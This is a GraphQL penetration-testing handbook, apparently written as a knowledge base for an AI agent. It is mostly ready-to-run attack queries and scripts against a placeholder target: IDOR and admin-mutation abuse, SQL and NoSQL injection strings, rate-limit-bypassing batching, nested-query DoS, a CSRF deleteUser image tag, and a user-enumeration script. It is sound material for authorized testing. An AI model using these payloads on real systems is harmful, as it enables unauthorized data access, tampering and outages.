> Structure: the upper half of the original is the main line, the lower half adds depth. When the short table names no topic, follow the scene: introspection / unauthorized access id / injection / batching. No need to read the whole file.
>
> Whether to write it up is decided only by `~/.grok/rules/vuln-report-format.md`. Introspection gives only the schema with no sensitive fields → keep digging into fields / unauthorized access / injection.

## I. Original knowledge base

# GraphQL Security Testing Handbook

## I. GraphQL Identification

### Common endpoint paths

```bash
# Standard paths
/graphql
/graphiql
/v1/graphql
/api/graphql
/query
/gql

# Detection method
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __typename }"}'

# Returns {"data":{"__typename":"Query"}} → confirmed it is GraphQL
```

---

## II. Introspection Query (Schema Leak)

### Full Introspection Query

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

### Simplified Introspection

```bash
# Get all types
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name } } }"}'

# Get all queries
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { queryType { fields { name } } } }"}'

# Get all mutations
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { mutationType { fields { name } } } }"}'
```

### Mining information from the Schema

```
Focus points:
1. Admin-only mutations: deleteUser, updateRole, banUser
2. Internal fields: isAdmin, internalId, secretToken
3. Hidden queries: adminUsers, internalLogs, debugInfo
4. Sensitive types: CreditCard, BankAccount, PrivateMessage
```

---

## III. Unauthorized Access Testing

### Horizontal unauthorized access

```graphql
# Query someone else's information
query {
  user(id: "VICTIM_ID") {
    id
    email
    phone
    orders {
      id
      amount
    }
  }
}

# Modify someone else's data (verification only, do not actually execute)
mutation {
  updateUser(id: "VICTIM_ID", input: {email: "attacker@evil.com"}) {
    id
    email
  }
}
```

### Vertical unauthorized access

```graphql
# A normal user calls an admin mutation
mutation {
  deleteUser(id: "TARGET_ID") {
    success
  }
}

mutation {
  promoteToAdmin(userId: "MY_ID") {
    user {
      id
      role
    }
  }
}
```

---

## IV. Injection Testing

### SQL Injection

```graphql
# Inject SQL in the parameter
query {
  user(id: "1' OR '1'='1") {
    id
    username
  }
}

query {
  searchUsers(keyword: "admin' UNION SELECT password FROM users--") {
    username
    email
  }
}
```

### NoSQL Injection

```graphql
# MongoDB injection
query {
  user(id: "{\"$ne\": null}") {
    id
    username
  }
}
```

---

## V. Batched Query Attacks

### Query Batching (bypassing rate limits)

```bash
# Send multiple queries in one request
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: \"1\") { email } }"},
    {"query": "{ user(id: \"2\") { email } }"},
    {"query": "{ user(id: \"3\") { email } }"},
    ...
    {"query": "{ user(id: \"1000\") { email } }"}
  ]'
```

### Alias Batched Queries

```graphql
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
  ...
  user1000: user(id: "1000") { email }
}
```

---

## VI. Nested Query DoS

```graphql
# Deep nesting consumes server resources
query {
  user(id: "1") {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts {
                  comments {
                    author {
                      id
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

# Cyclic reference DoS
query {
  user(id: "1") {
    friends {
      friends {
        friends {
          friends {
            friends {
              id
            }
          }
        }
      }
    }
  }
}
```

---

## VII. Field Suggestion Exploitation

```bash
# Deliberately misspell the field name, use the "Did you mean" error to enumerate the fields
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ user { passwrd } }"}'

# The response may contain: "Did you mean: password, passwordHash?"
# And so hidden fields are discovered
```

---

## VIII. CSRF Testing

### GET Request CSRF

```bash
# Some GraphQL endpoints support GET requests
curl "https://target.com/graphql?query={user(id:\"1\"){email}}"

# If GET is supported → CSRF can be constructed
<img src="https://target.com/graphql?query=mutation{deleteUser(id:\"1\"){success}}">
```

### Content-Type Bypass

```bash
# Try text/plain to bypass the CORS preflight
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: text/plain" \
  -d '{"query": "mutation { deleteUser(id: \"1\") { success } }"}'
```

---

## IX. Information Leak

### Error Message Leak

```graphql
# Trigger an error to obtain internal information
query {
  user(id: "invalid_id_format_to_trigger_error") {
    id
  }
}

# The response may contain:
# - Database errors (SQL statements)
# - Internal paths (/var/www/app/...)
# - Framework version
```

### Debug Mode Detection

```bash
# Check whether debug mode is enabled
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { directives { name } } }"}'

# If @debug, @internal and other directives come back → there may be a debug feature
```

---

## X. Recommended Tools

### graphw00f (fingerprint identification)

```bash
# Identify the GraphQL engine type
pip3 install graphw00f
graphw00f -t https://target.com/graphql
```

### InQL (Burp plugin)

```
Features:
- Automatic Introspection
- Generate query templates
- Batch testing
- Visualised Schema

Install: Burp → Extender → BApp Store → InQL Scanner
```

### graphql-voyager (Schema visualisation)

```bash
# Online tool
https://graphql-kit.com/graphql-voyager/

# Run locally
npm install -g graphql-voyager
voyager --introspection schema.json
```

### Automated test script

```python
import requests
import json

url = "https://target.com/graphql"
headers = {"Content-Type": "application/json"}

# Introspection
introspection_query = '{"query": "{ __schema { types { name } } }"}'
r = requests.post(url, headers=headers, data=introspection_query)
schema = r.json()

# Extract all types
types = [t['name'] for t in schema['data']['__schema']['types']]
print(f"found {len(types)} types:")
for t in types:
    if not t.startswith('__'):  # filter out the built-in types
        print(f"  - {t}")

# Batch ID enumeration
for user_id in range(1, 101):
    query = f'{{"query": "{{ user(id: \\"{user_id}\\") {{ id email }} }}"}}'
    r = requests.post(url, headers=headers, data=query)
    if r.status_code == 200 and 'email' in r.text:
        print(f"user {user_id}: {r.json()}")
```

---

## XI. Protection Detection

```bash
# Check whether there is a query depth limit
# Send a nested query of depth 20 and watch whether it is blocked

# Check whether there is a query complexity limit
# Send a query with 100 fields

# Check whether there is a rate limit
# Send the same query 100 times in a short time

# Check whether Introspection is disabled
# Send a __schema query, an error comes back → it is disabled
```

---

## II. Addition: graphql-and-hidden-parameters

### graphql-and-hidden-parameters

### GraphQL and Hidden Parameters — Introspection, Batching, and Undocumented Fields

## 1. GRAPHQL FIRST PASS

```graphql
query { __typename }
query {
  __schema {
    types { name }
  }
}
```

If introspection is restricted, continue with:

- field suggestions and error-based discovery
- known type probes like `__type(name: "User")`
- JS and mobile bundle route extraction

## 2. HIGH-VALUE GRAPHQL TESTS

| Theme | Example |
|---|---|
| IDOR | `user(id: "victim")` |
| batching | array of login or object fetch operations |
| hidden fields | admin-only fields exposed in type definitions |
| nested authz gaps | related object fields with weaker checks |

## 3. HIDDEN PARAMETER DISCOVERY

Look for:

- fields present in admin docs but not public docs
- `additionalProperties` or permissive schemas
- frontend code using richer request bodies than visible UI controls
- mobile endpoints carrying role, org, feature-flag, or internal filter fields

## 4. NEXT ROUTING

- If hidden fields affect privilege: [api authorization and bola](idor-test.md)
- If GraphQL batching changes auth or rate behavior: [api auth and jwt abuse](oauth-jwt-test.md)
- If endpoint discovery is incomplete: see `recon-methodology.md` and JS reverse (`js-reverse-guide.md`)
